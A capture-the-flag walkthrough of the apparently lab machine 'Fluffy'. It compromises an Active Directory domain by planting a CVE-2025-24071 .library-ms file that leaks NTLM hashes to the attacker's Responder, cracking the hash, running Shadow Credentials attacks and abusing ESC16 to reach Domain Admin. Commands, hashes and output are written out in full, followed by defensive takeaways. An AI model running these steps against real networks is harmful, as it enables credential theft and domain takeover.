---
title: "Fluffy"
slug: "fluffy"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "bloodhound-and-share-enumeration"
    label: "BloodHound and Share Enumeration"
  - id: "looting-the-it-share"
    label: "Looting the IT Share"
  - id: "ntlm-theft-via-cve-2025-24071"
    label: "NTLM Theft via CVE-2025-24071"
  - id: "service-account-takeover-via-shadow-credentials"
    label: "Service Account Takeover via Shadow Credentials"
  - id: "user-flag"
    label: "User Flag"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I ran a full-port service scan against the target.

```
$ nmap -p- --min-rate=3000 --max-retries=3 -T4 -sCV 10.129.232.88 -Pn
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-18 11:28 +0000
Nmap scan report for 10.129.232.88
Host is up (0.12s latency).
Not shown: 65516 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-18 18:29:24Z)
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-11-18T18:31:06+00:00; +7h00m02s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2026-11-18T18:31:05+00:00; +7h00m01s from scanner time.
3268/tcp  open  tcpwrapped
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-11-18T18:31:08+00:00; +7h00m01s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  adws?
49667/tcp open  unknown
49689/tcp open  tcpwrapped
49690/tcp open  unknown
49698/tcp open  unknown
49704/tcp open  msrpc         Microsoft Windows RPC
49714/tcp open  msrpc         Microsoft Windows RPC
49735/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2026-11-18T18:30:30
|_  start_date: N/A
|_clock-skew: mean: 7h00m01s, deviation: 0s, median: 7h00m00s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 180.36 seconds
```

> **Note:** The host is the domain controller for `fluffy.htb` (DC01), running the usual domain controller services.

I added the domain and DC hostnames to my hosts file.

```
$ echo '10.129.232.88    fluffy.htb dc01.fluffy.htb' | sudo tee -a /etc/hosts
```

The scan showed a 7-hour clock skew, so I synced my clock to the DC to avoid Kerberos clock-skew errors.

```
$ sudo rdate -n 10.129.232.88
```

## BloodHound and Share Enumeration

Fluffy box is an assumed-breach scenario where it hands out a starting account, `j.fleischman:J0elTHEM4n1990!`, so I enumerate the domain with credentials already in hand.

I collected the domain data with BloodHound.

```
$ bloodhound-ce-python -u j.fleischman -p 'J0elTHEM4n1990!' -d fluffy.htb -ns 10.129.232.88 --dns-tcp --zip -c all
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: fluffy.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::d5c6:e983:c24c:35f8
INFO: Trying LDAP connection to dead:beef::d5c6:e983:c24c:35f8
INFO: Testing resolved hostname connectivity dead:beef::115
INFO: Trying LDAP connection to dead:beef::115
INFO: Found 10 users
INFO: Found 54 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.fluffy.htb
INFO: Done in 01M 26S
INFO: Compressing output into 20261118183816_bloodhound.zip
```

I enumerated the SMB shares with NetExec, and the non-standard IT share granted READ,WRITE access.

```
$ nxc smb dc01.fluffy.htb -u j.fleischman -p 'J0elTHEM4n1990!' --shares                                            
SMB         10.129.232.88   445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.88   445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990!
SMB         10.129.232.88   445    DC01             [*] Enumerated shares
SMB         10.129.232.88   445    DC01             Share           Permissions     Remark
SMB         10.129.232.88   445    DC01             -----           -----------     ------
SMB         10.129.232.88   445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.88   445    DC01             C$                              Default share
SMB         10.129.232.88   445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.88   445    DC01             IT              READ,WRITE
SMB         10.129.232.88   445    DC01             NETLOGON        READ            Logon server share
SMB         10.129.232.88   445    DC01             SYSVOL          READ            Logon server share
```

## Looting the IT Share

I connected to the IT share and downloaded everything.

```
$ smbclient -U "j.fleischman%J0elTHEM4n1990!" \\\\dc01.fluffy.htb\\IT
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Nov 18 18:51:13 2026
  ..                                  D        0  Wed Nov 18 18:51:13 2026
  Everything-1.4.1.1026.x64           D        0  Fri Apr 18 15:08:44 2025
  Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 15:04:05 2025
  KeePass-2.58                        D        0  Fri Apr 18 15:08:38 2025
  KeePass-2.58.zip                    A  3225346  Fri Apr 18 15:03:17 2025
  Upgrade_Notice.pdf                  A   169963  Sat May 17 14:31:07 2025

		5842943 blocks of size 4096. 1932641 blocks available
smb: \> !mkdir IT
smb: \> lcd IT
smb: \> prompt off
smb: \> recurse on
smb: \> mget *
<SNIP>
smb: \> exit
```

A local tree showed the installer bundles and an upgrade notice.

```
$ tree IT
IT
├── Everything-1.4.1.1026.x64
│   ├── everything.exe
│   └── Everything.lng
├── Everything-1.4.1.1026.x64.zip
├── KeePass-2.58
│   ├── KeePass.chm
│   ├── KeePass.exe
│   ├── KeePass.exe.config
│   ├── KeePassLibC32.dll
│   ├── KeePassLibC64.dll
│   ├── KeePass.XmlSerializers.dll
│   ├── Languages
│   ├── License.txt
│   ├── Plugins
│   ├── ShInstUtil.exe
│   └── XSL
│       ├── KDBX_Common.xsl
│       ├── KDBX_DetailsFull_HTML.xsl
│       ├── KDBX_DetailsLight_HTML.xsl
│       ├── KDBX_PasswordsOnly_TXT.xsl
│       └── KDBX_Tabular_HTML.xsl
├── KeePass-2.58.zip
└── Upgrade_Notice.pdf

6 directories, 18 files
```

The PDF was an internal patch announcement listing recently disclosed CVEs.

[![The Upgrade_Notice.pdf patch announcement listing 2025 CVEs](/images/walkthroughs/fluffy/upgrade-notice-cves.png)](/images/walkthroughs/fluffy/upgrade-notice-cves.png)

> **Note:** CVE-2025-24071 lines up with my write access to the share. A `.library-ms` file placed in a browsed folder causes Explorer to connect to an attacker UNC path, leaking the browsing user's NetNTLMv2 hash.

## NTLM Theft via CVE-2025-24071

I used ntlm_theft to build a `.library-ms` file pointing back at my host.

```
$ python3 ntlm_theft.py -g libraryms -s 10.10.14.56 -f fluffy
Created: fluffy/fluffy.library-ms (BROWSE TO FOLDER)
Generation Complete.
```

I started Responder to catch the incoming authentication.

```
$ sudo responder -I tun0
<SNIP>
[+] Listening for events...
```

I uploaded the `.library-ms` file to the writable IT share.

```
$ smbclient -U "j.fleischman%J0elTHEM4n1990!" \\\\dc01.fluffy.htb\\IT -c "put fluffy.library-ms"
putting file fluffy.library-ms as \fluffy.library-ms (4.4 kB/s) (average 4.4 kB/s)
```

Seconds later Responder caught p.agila's NetNTLMv2 hash.

```
[SMB] NTLMv2-SSP Client   : 10.129.232.88
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:89854c545ff4d40c:39C02DAE902B55D1A0570553A99C5C83:01010000000000000098C4239277DD011766546AB381327D00000000020008004F0056003700520001001E00570049004E002D0046004100440042004D0050003600480033004F00540004003400570049004E002D0046004100440042004D0050003600480033004F0054002E004F005600370052002E004C004F00430041004C00030014004F005600370052002E004C004F00430041004C00050014004F005600370052002E004C004F00430041004C00070008000098C4239277DD01060004000200000008003000300000000000000001000000002000007F02E47CA7D5E262FDE7989E9A9ED88A92836CB2D506713957EE4B3AFC47D7300A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00350036000000000000000000
```

I cracked the NetNTLMv2 hash with hashcat mode 5600 and rockyou.

```
$ hashcat -m 5600 p.agila.hash /usr/share/wordlists/rockyou.txt
<SNIP>
P.AGILA::FLUFFY:89854c545ff4d40c:39c02dae902b55d1a0570553a99c5c83:01010000000000000098c4239277dd011766546ab381327d00000000020008004f0056003700520001001e00570049004e002d0046004100440042004d0050003600480033004f00540004003400570049004e002d0046004100440042004d0050003600480033004f0054002e004f005600370052002e004c004f00430041004c00030014004f005600370052002e004c004f00430041004c00050014004f005600370052002e004c004f00430041004c00070008000098c4239277dd01060004000200000008003000300000000000000001000000002000007f02e47ca7d5e262fde7989e9a9ed88a92836cb2d506713957ee4b3afc47d7300a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e00350036000000000000000000:prometheusx-303
<SNIP>
```

## Service Account Takeover via Shadow Credentials

BloodHound showed p.agila in Service Account Managers, which has GenericAll over the Service Accounts group.

[![BloodHound graph showing p.agila MemberOf Service Account Managers with GenericAll over the Service Accounts group](/images/walkthroughs/fluffy/bh-service-account-managers.png)](/images/walkthroughs/fluffy/bh-service-account-managers.png)

The Service Accounts group in turn has `GenericWrite` over three service accounts.

[![BloodHound graph showing the Service Accounts group with GenericWrite over ldap_svc, ca_svc and winrm_svc](/images/walkthroughs/fluffy/bh-service-accounts-genericwrite.png)](/images/walkthroughs/fluffy/bh-service-accounts-genericwrite.png)

> **Note:** Adding p.agila to Service Accounts inherits `GenericWrite` over all three service accounts. `GenericWrite` lets me write a target's `msDS-KeyCredentialLink` attribute, the Shadow Credentials attack, so I can authenticate as each account with a certificate and pull its NT hash.

I added p.agila to the Service Accounts group with bloodyAD.

```
$ bloodyad -u p.agila -p 'prometheusx-303' -d fluffy.htb  --dc-ip 10.129.232.88 add groupMember 'Service Accounts'
p.agila
[+] p.agila added to Service Accounts
```

Now holding GenericWrite, I ran a Shadow Credentials attack to recover winrm_svc's NT hash.

```
$ certipy-ad shadow auto -u 'p.agila' -p 'prometheusx-303' -dc-ip 10.129.232.88 -account winrm_svc
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'winrm_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'df52b79da1ec49ea877f5968a9242957'
[*] Adding Key Credential with device ID 'df52b79da1ec49ea877f5968a9242957' to the Key Credentials for 'winrm_svc'
[*] Successfully added Key Credential with device ID 'df52b79da1ec49ea877f5968a9242957' to the Key Credentials for 'winrm_svc'
[*] Authenticating as 'winrm_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'winrm_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'winrm_svc.ccache'
[*] Wrote credential cache to 'winrm_svc.ccache'
[*] Trying to retrieve NT hash for 'winrm_svc'
[*] Restoring the old Key Credentials for 'winrm_svc'
[*] Successfully restored the old Key Credentials for 'winrm_svc'
[*] NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
```

I repeated the attack against ldap_svc.

```
$ certipy-ad shadow auto -u 'p.agila' -p 'prometheusx-303' -dc-ip 10.129.232.88 -account ldap_svc
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'ldap_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '029edbc72a3a4182a8582a391de43a0b'
[*] Adding Key Credential with device ID '029edbc72a3a4182a8582a391de43a0b' to the Key Credentials for 'ldap_svc'
[*] Successfully added Key Credential with device ID '029edbc72a3a4182a8582a391de43a0b' to the Key Credentials for 'ldap_svc'
[*] Authenticating as 'ldap_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ldap_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ldap_svc.ccache'
[*] Wrote credential cache to 'ldap_svc.ccache'
[*] Trying to retrieve NT hash for 'ldap_svc'
[*] Restoring the old Key Credentials for 'ldap_svc'
[*] Successfully restored the old Key Credentials for 'ldap_svc'
[*] NT hash for 'ldap_svc': 22151d74ba3de931a352cba1f9393a37
```

And once more for ca_svc.

```
$ certipy-ad shadow auto -u 'p.agila' -p 'prometheusx-303' -dc-ip 10.129.232.88 -account ca_svc
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'ca_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '8586154292f249ae94cb140ff29caf08'
[*] Adding Key Credential with device ID '8586154292f249ae94cb140ff29caf08' to the Key Credentials for 'ca_svc'
[*] Successfully added Key Credential with device ID '8586154292f249ae94cb140ff29caf08' to the Key Credentials for 'ca_svc'
[*] Authenticating as 'ca_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ca_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8
```

## User Flag

Using winrm_svc's hash I logged in over WinRM, and read the user flag from its desktop.

```
$ evil-winrm -i dc01.fluffy.htb -u winrm_svc -H 33bd09dcd697600edf6b3a7af4875767
<SNIP>
*Evil-WinRM* PS C:\Users\winrm_svc\Documents> cat ..\desktop\user.txt
61c9************************7ceb
```

## Privilege Escalation

ca_svc belongs to Cert Publishers, which has enrolment rights on the CA.

[![BloodHound graph showing ca_svc and DC01 as MemberOf the Cert Publishers group](/images/walkthroughs/fluffy/bh-cert-publishers.png)](/images/walkthroughs/fluffy/bh-cert-publishers.png)

Running Certipy as ca_svc flagged the CA as vulnerable to ESC16.

```
$ certipy-ad find -vulnerable -stdout -u ca_svc -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.232.88 -target 10.129.232.88
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates
```

> **Note:** ESC16 means the CA has the SID security extension (`szOID_NTDS_CA_SECURITY_EXT`, OID `1.3.6.1.4.1.311.25.2`) globally disabled, so issued certificates are mapped to accounts by UPN alone and not by a hard SID. Since I control `ca_svc`, I can set its `userPrincipalName` to `administrator@fluffy.htb`, enrol a certificate, then restore the UPN. With no SID binding it to `ca_svc`, the certificate authenticates as administrator.

I changed ca_svc's userPrincipalName to administrator@fluffy.htb.

```
$ certipy-ad account update -u ca_svc -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.232.88 -user ca_svc -upn 'administrator@fluffy.htb'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator@fluffy.htb
[*] Successfully updated 'ca_svc'
```

Then I requested a certificate as ca_svc using the default User template.

```
$ certipy-ad req -u ca_svc -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.232.88 -ca 'fluffy-DC01-CA' -template 'User'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@fluffy.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

I reverted ca_svc's UPN back to its original value to avoid a UPN collision.

```
$ certipy-ad account update -u ca_svc -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.232.88 -user ca_svc -upn 'ca_svc@fluffy.htb'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc@fluffy.htb
[*] Successfully updated 'ca_svc'
```

I authenticated with the certificate and recovered the administrator NT hash.

```
$ certipy-ad auth -pfx administrator.pfx -domain fluffy.htb -dc-ip 10.129.232.88
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@fluffy.htb'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

## Root Flag

I authenticated to the DC via WinRM as domain admin, then I read the root flag.

```
$ evil-winrm -i dc01.fluffy.htb -u administrator -H 8da83a3fa618b6e3a00e93f676c92a6e
<SNIP>
*Evil-WinRM* PS C:\Users\Administrator\Documents> cat ..\desktop\root.txt
690e************************379b
```

## Key Takeaways

**A writable share is an authentication-leak vector.** Write access to the `IT` share let me plant a `.library-ms` file (CVE-2025-24071) that coerced a domain user into authenticating to my Responder, handing me a crackable NetNTLMv2 hash. Shares should grant write access only where it is genuinely needed, hosts should be patched against the file-handler coercion bugs, and outbound SMB to untrusted networks should be blocked so a leaked hash never leaves the environment.

**Loose ACL permissions chain into full control.** p.agila's membership of Service Account Managers gave it `GenericAll` over the Service Accounts group, which held `GenericWrite` over three service accounts, so one group-add let me take over all three with Shadow Credentials. Delegated rights over groups and accounts should be audited with BloodHound and kept to the minimum, and `msDS-KeyCredentialLink` writes restricted and monitored.

**AD CS misconfigurations turn one enrolment right into Domain Admin.** With the CA's SID security extension disabled (ESC16), I set a controlled account's UPN to the administrator, enrolled a certificate under the default User template, and authenticated as Domain Admin. CAs should enforce strong certificate mapping with the SID extension enabled, enrolment rights should be tightly scoped, and changes to `userPrincipalName` on service accounts should raise an alert.
